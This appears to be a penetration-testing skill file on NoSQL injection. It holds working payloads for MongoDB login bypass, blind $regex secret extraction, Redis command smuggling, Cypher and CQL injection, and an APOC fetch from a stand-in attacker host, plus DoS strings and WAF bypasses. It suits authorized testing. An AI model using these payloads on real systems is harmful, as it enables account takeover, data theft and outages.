---
name: nosql-injection
description: Testing NoSQL injection — MongoDB operator injection, authentication bypass, blind extraction, GraphQL variable injection, plus the attack surfaces specific to Redis, DynamoDB, Elasticsearch, and Neo4j
triggers: "mongodb, mongod, nosql, mongo express"
---

# NoSQL Injection

NoSQL injection appears where input handling meets query interpretation. SQL injection corrupts syntax; NoSQL attacks usually inject operators (MongoDB's `$gt`, `$regex`, `$where`) or structure (nested JSON sub-documents). MongoDB dominates the discussion, but Redis, Elasticsearch, DynamoDB, Cassandra, CouchDB, and Neo4j have their own surfaces. A common cross-cutting path is a GraphQL resolver that feeds variables directly into a NoSQL filter.

## Attack Surface

**Where input reaches a filter**
- JSON body fields that become query objects without conversion
- Form fields in bracket notation (`field[$ne]=`) that Express, PHP, and similar middleware turn into operator objects
- URL-encoded JSON in query strings, headers, and cookies
- GraphQL variables passed into resolver-level NoSQL filters

**Code shapes that enable it**
- Raw filter dicts/objects built from user input and handed to `find`/`findOne`/`aggregate`
- String concatenation into Cypher / CQL / Redis commands instead of the driver's parameterized form
- ODM passthrough: Mongoose `{strict: false}`, Morphia raw `where()`, PyMongo `find()` with unsanitized JSON dicts (legacy `eval()` is fatal)
- Server-side JavaScript surfaces: `$where`, `$function`, `$accumulator`, CouchDB `_design` views

**Stores in scope**
MongoDB comes first, then Redis, Elasticsearch, DynamoDB, Cassandra, CouchDB, Neo4j. Couchbase / DocumentDB / HBase / ScyllaDB / Memcached follow the same operator-injection or command-smuggling models, and DocumentDB accepts MongoDB payloads unchanged.

## High-Value Targets

- Login and authentication endpoints (username/password fields)
- Search and filter APIs (catalog, user search, admin lookup)
- Password reset and token lookup flows
- Admin queries filtering by role, plan, or privilege fields
- Endpoints accepting raw JSON objects as query parameters

## Reconnaissance

### Content-Type and Input Shape

- Endpoints taking `application/json` can receive operator objects unchanged
- Endpoints taking `application/x-www-form-urlencoded` turn bracket notation `username[$ne]=x` into `{username: {$ne: 'x'}}` in many frameworks (Express `body-parser`, PHP)
- Determine whether the backend is Mongoose, the native MongoDB driver, or a REST ODM wrapper

### Error Fingerprinting

- Send malformed JSON: `{"username": {"$gt": ""}}`
- Send bracket notation as form data: `username[$gt]=`
- Look for MongoDB error text: `MongoError`, `CastError`, `ValidationError`
- Stack traces leaking collection names, field names, driver version

### Operator Probe

Test whether operators survive to the database:
```json
{"username": {"$gt": ""}, "password": {"$gt": ""}}
```
A successful login, or any response change, confirms operator injection.

## Key Vulnerabilities

### MongoDB Authentication Bypass

The classic attack against login queries shaped like `db.users.findOne({username: input.username, password: input.password})`:

**JSON body injection:**
```json
{"username": {"$ne": null}, "password": {"$ne": null}}
```
This matches the first document where both fields are non-null, usually the first user/admin.

**Form body (bracket notation):**
```
username[$ne]=invalid&password[$ne]=invalid
```

**Variations:**
```json
{"username": "admin", "password": {"$gt": ""}}
{"username": {"$regex": ".*"}, "password": {"$gt": ""}}
{"username": {"$in": ["admin", "administrator", "root"]}, "password": {"$gt": ""}}
```

### Blind Data Extraction via `$regex`

When the result never appears in the body but something remains observable (boolean response, redirect, timing), extract field values character by character with `$regex`:
```json
{"username": "admin", "password": {"$regex": "^a"}}
{"username": "admin", "password": {"$regex": "^b"}}
...
```
A binary search over the character set cuts the request count. It works on any string field (token, reset code, API key).

### `$where` JavaScript Injection

Where `$where` is enabled (off by default from MongoDB 7.0+; MongoDB 4.4–6.x deprecated it yet left `javascriptEnabled` defaulting to `true`), arbitrary server-side JavaScript runs:
```json
{"$where": "function(){return this.role == 'admin'}"}                          // direct filter — returns matching documents
{"$where": "function(){return this.username == 'admin' && sleep(2000)}"}       // timing oracle only — sleep() returns undefined (falsy), so no documents are returned; observe latency
```
Older MongoDB exposes `sleep()` for blind extraction through response-time differences.

### `$function` and `$accumulator` (MongoDB 4.4+)

Server-side JavaScript for aggregations. `$function` must sit in an expression context (`$expr`, `$project`, `$addFields`, and friends), never as a top-level filter:
```json
{"$expr": {"$function": {"body": "function(doc){return doc.role == 'admin'}", "args": ["$$ROOT"], "lang": "js"}}}
```
The same `javascriptEnabled` gate applies, but aggregation endpoints provide another route. Useful when `$where` is filtered at the query layer but aggregate pipelines remain user-influenceable.

### Aggregation Pipeline Injection

`$match`, `$lookup`, and `$project` accept the same operator payloads as `find()`. The highest-impact case is a user-controlled `$lookup.from`: it moves the query onto another collection (say `orders` into `users`) and leaks cross-tenant data.

### Redis Command Injection

When Redis commands are assembled by string concatenation:
```python
redis.execute_command(f"SET {user_key} {value}")
```
Insert newline characters (`\r\n`) to append more Redis commands (RESP protocol injection):
```
key\r\nSET backdoor attacker_controlled\r\nSET dummy
```

### Elasticsearch Query String Injection

`query_string` and `simple_query_string` use Lucene syntax. Unfiltered user input:
```
q=normal+search            →   normal results
q=*                        →   all documents
q=role:admin               →   filter by field
q=_exists_:password_hash   →   existence probe
```

Painless scripting through `_update`:
```json
{"script": {"source": "ctx._source.role = params.r", "params": {"r": "admin"}}}
```
If `source` comes from user input, arbitrary Painless executes.

### DynamoDB FilterExpression Injection

PartiQL injection broadens whatever the query intended:
```sql
-- Intended:
SELECT * FROM Users WHERE username = 'input'

-- Injected:
SELECT * FROM Users WHERE username = 'x' OR '1'='1
```

### Cassandra CQL Injection

CQL resembles SQL, so concatenation instead of binding through `session.prepare()` produces the familiar pattern:

```
username: ' OR '1'='1' ALLOW FILTERING --
username: 'x' OR token(username) > token('a') ALLOW FILTERING --
```

No native `SLEEP` or OOB primitive exists, so detection stays boolean/error-based.

### CouchDB Mango and View Injection

Mango selectors on `_find` take operator payloads shaped like MongoDB's:
```json
POST /db/_find  { "selector": {"username": "admin", "password": {"$gt": ""}} }
POST /db/_find  { "selector": {"role": {"$regex": "^admin"}} }
```

`_design` document injection: route user input into a design doc's `views.<name>.map` and that JavaScript runs server-side inside the Couch sandbox every time the view is queried:
```json
{"views": {"x": {"map": "function(doc){ emit(doc._id, doc) }"}}}
```

Before working on payloads, probe `_all_docs?include_docs=true` for unscoped enumeration and check for admin-party misconfigurations (`_users/_all_docs` reachable without auth).

### Neo4j Cypher Injection

Concatenating input into Cypher instead of passing a parameter (`$param`) opens the door:
```python
# Vulnerable
session.run(f"MATCH (u:User {{name: '{name}'}}) RETURN u")

# Injected: name = x'}) RETURN u UNION MATCH (u:User) RETURN u //
```

**APOC abuse** (when `apoc.*` procedures are enabled via `dbms.security.procedures.unrestricted`):
- `CALL apoc.load.json('http://attacker/x')` — SSRF and external data fetch
- `CALL apoc.cypher.run("...", {})` — dynamic query execution from a string
- `CALL dbms.security.listUsers()` — user enumeration on misconfigured Community Edition

### GraphQL Variable Injection

Resolvers that pass variables into a backing NoSQL filter are a common chained vector:
```graphql
query Login($input: UserFilter!) {
  user(filter: $input) { id role }
}
```
Once `$input` reaches `db.users.findOne(input)`, send:
```json
{"input": {"username": "admin", "password": {"$ne": ""}}}
```
Introspection (`__schema`, `__type`) reveals which input types accept arbitrary objects. Those are the operator-injection candidates.

### Server-Side JavaScript Detection and DoS

Fingerprint SSJS state before investing in `$where` / `$function` payloads:
```javascript
db.adminCommand({getParameter: 1, javascriptEnabled: 1})
```

DoS surface (only with explicit authorization scope):
- **ReDoS**: `{"field": {"$regex": "^(a+)+$"}}` against long values triggers catastrophic backtracking
- **Large `$in` arrays**: thousands of values force linear scans on unindexed fields
- **Infinite `$where` loops**: `{"$where": "while(true){}"}` where SSJS is enabled and query timeouts are not
- **Heavy aggregations**: chained `$lookup` across large unindexed collections

## Bypass Techniques

**Type Coercion**
- Send operators as arrays: `{"$gt": [""]}` — some drivers coerce arrays
- Mix string and object types in one request to trip different parser branches

**Encoding**
- URL-encode brackets: `username%5B%24ne%5D=x` → `username[$ne]=x`
- Double-encode for WAFs in front of JSON-parsing backends

**Operator Alternatives**
- `$nin`, `$exists: false`, `$type` achieve the same result when `$ne` is filtered
- Wrap another operator in `$not`: `{"field": {"$not": {"$eq": "value"}}}`
- Pair `$expr` with `$ne` for harder comparisons: `{"$expr": {"$ne": ["$password", "wrong"]}}`

**Structure Manipulation**
- Dotted key versus nested object: `{"a.b": "c"}` vs `{"a": {"b": "c"}}`. Sanitizers often strip one and pass the other
- Array versus object operator wrapping: some parsers read `["$or", ...]` as operator arrays
- Prototype pollution: `__proto__` and `constructor.prototype` keys in JSON bodies poisoning Object prototypes that query builders consume later
- `$regex` with the case-insensitive flag (`"$options": "i"`) widening matches that case-sensitive filters miss

## Testing Methodology

1. **Find query-taking endpoints**: login, search, filter, lookup
2. **Determine the format**: JSON body, form fields, or URL params
3. **Send error probes**: malformed operator objects, then read the MongoDB/driver errors
4. **Attempt operator injection**: `$ne`, `$gt`, and `$regex` at the login endpoint
5. **Establish a boolean oracle**: response, status, or redirect that differs between true and false predicates
6. **Extract blindly**: `$regex` one character at a time on sensitive fields (token, reset code)
7. **Test `$where`**: on an older MongoDB, try JavaScript sleep-based timing
8. **Hit aggregation endpoints**: put operators in `filter`/`match`/`sort` fields
9. **Cover other stores**: Elasticsearch `query_string`, Redis command building, DynamoDB PartiQL, CouchDB Mango selectors, Neo4j Cypher concatenation, Cassandra CQL
10. **Test GraphQL resolvers**: pass operator objects into any input type that reaches a NoSQL filter, and use `__schema` introspection to find candidates

## Validation

1. Prove authentication bypass: send the operator payload and confirm login succeeds for any/first account
2. Extract a verifiable secret (password hash, reset token, API key) via `$regex` blind extraction
3. Show two distinct operator payloads working, ruling out coincidence
4. Put the two requests side by side: the ordinary one returns 401, the injected one 200
5. For `$where`: demonstrate a timing difference with and without `sleep()`

## False Positives

- A query builder that casts input to string before building the query (Mongoose `strict` mode on)
- Sanitization stripping operator keys before they reach the driver
- JSON endpoints that cast the `password` field to string, collapsing the operator to `[object Object]`
- Response differences caused by validation errors rather than operator execution

## Impact

- Authentication bypass giving up arbitrary accounts, or every account
- Blind regex enumeration extracting tokens, hashed passwords, and PII
- Privilege escalation when admin/superuser records appear in a response
- Bulk data theft through `$ne`/`$regex`/`$gt` filters widened past intent
- Server-side JavaScript execution via `$where` on unpatched MongoDB

## Pro Tips

1. Always try both the JSON body (`{"field": {"$ne": null}}`) and bracket notation (`field[$ne]=`); middleware differs
2. Aim `$regex` extraction at reset token and API key fields, not just passwords
3. Read the MongoDB version from errors or `/admin/serverStatus`. `$where` remains active by default on pre-7.0 instances, 4.4–6.x included, where `javascriptEnabled` was deprecated without being disabled and stays exploitable unless hardened
4. On Elasticsearch, try `_cat/indices`, `_mapping`, and `_search` with `query_string: *` before script injection
5. Pair an authentication bypass with a follow-up request to `/admin` or `/api/users` to widen impact
6. Automate `$regex` extraction with binary search: 7 requests per character versus 94 for a linear sweep
7. GraphQL resolvers are underexplored. Try operator objects in any input type that reaches a NoSQL filter, and let introspection suggest candidate fields

## Summary

NoSQL injection shares SQL injection's root cause (input steering query structure) but arrives through embedded operators rather than broken syntax. MongoDB is the primary target. Enforce schema validation, use the parameterized equivalents (strict mode, typed schemas), and never let raw input become a query object.
